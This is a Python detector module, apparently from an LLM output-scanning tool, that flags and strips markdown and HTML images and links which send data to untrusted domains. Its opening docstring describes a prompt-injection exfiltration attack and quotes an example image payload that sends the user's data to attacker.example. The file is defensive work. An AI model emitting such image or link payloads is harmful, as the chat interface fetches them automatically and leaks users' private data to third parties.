"""Data exfiltration through links and images in model output.

A classic attack: injected text tells the model to answer with
![x](https://attacker.example/log?d=<the user's data>). Chat UIs fetch the
image automatically, so the data leaves without a single click.
"""

from __future__ import annotations

import re
from urllib.parse import urlsplit

from ..models import Category, Direction, Finding, ScanContext, Severity
from .base import Detector

_MD_IMAGE = re.compile(r"!\[([^\]\n]{0,500})\]\(\s*<?(https?://[^\s)>]+)>?(?:\s+[\"'][^\"'\n]*[\"'])?\s*\)", re.I)
_HTML_IMG = re.compile(r"<img\b[^>]*?\bsrc\s*=\s*[\"']?(https?://[^\s\"'>]+)[^>]*>", re.I)
_MD_LINK = re.compile(r"(?<!!)\[([^\]\n]{0,500})\]\(\s*<?(https?://[^\s)>]+)>?(?:\s+[\"'][^\"'\n]*[\"'])?\s*\)", re.I)
_MD_REF_DEF = re.compile(r"^[ \t]*\[[^\]\n]+\]:[ \t]*<?(https?://\S+?)>?[ \t]*$", re.I | re.M)


def _host_allowed(host: str | None, allowed: tuple[str, ...]) -> bool:
    if not host:
        return False
    host = host.lower().rstrip(".")
    return any(host == d or host.endswith("." + d) for d in (a.lower().lstrip(".") for a in allowed))


def _carries_data(url: str) -> bool:
    parts = urlsplit(url)
    if len(parts.query) > 30:
        return True
    return any(len(seg) >= 40 for seg in parts.path.split("/"))


class ExfiltrationDetector(Detector):
    name = "exfiltration"
    directions = frozenset({Direction.OUTPUT})

    def scan(self, text: str, ctx: ScanContext) -> list[Finding]:
        out: list[Finding] = []
        allowed = ctx.allowed_domains

        def image_finding(start: int, end: int, url: str) -> None:
            host = urlsplit(url).hostname
            if _host_allowed(host, allowed):
                return
            data = _carries_data(url)
            out.append(
                Finding(
                    detector=self.name,
                    category=Category.EXFILTRATION,
                    severity=Severity.HIGH if data else Severity.MEDIUM,
                    start=start,
                    end=end,
                    message=(
                        f"image from untrusted domain {host} with data in the URL (zero-click exfiltration)"
                        if data
                        else f"image from untrusted domain {host}"
                    ),
                    label="IMAGE",
                    replacement=f"[image removed: {host}]",
                )
            )

        for m in _MD_IMAGE.finditer(text):
            image_finding(m.start(), m.end(), m.group(2))
        for m in _HTML_IMG.finditer(text):
            image_finding(m.start(), m.end(), m.group(1))

        for m in _MD_LINK.finditer(text):
            url = m.group(2)
            host = urlsplit(url).hostname
            if _host_allowed(host, allowed) or not _carries_data(url):
                continue
            out.append(
                Finding(
                    detector=self.name,
                    category=Category.EXFILTRATION,
                    severity=Severity.MEDIUM,
                    start=m.start(),
                    end=m.end(),
                    message=f"link to untrusted domain {host} with data in the URL",
                    label="LINK",
                    replacement=f"{m.group(1)} [link removed: {host}]",
                )
            )

        # Reference-style definitions ("[a]: https://...") can back images too.
        for m in _MD_REF_DEF.finditer(text):
            url = m.group(1)
            host = urlsplit(url).hostname
            if _host_allowed(host, allowed) or not _carries_data(url):
                continue
            out.append(
                Finding(
                    detector=self.name,
                    category=Category.EXFILTRATION,
                    severity=Severity.HIGH,
                    start=m.start(),
                    end=m.end(),
                    message=f"reference-style URL to untrusted domain {host} with data in it",
                    label="LINK",
                    replacement=f"[link removed: {host}]",
                )
            )
        return out
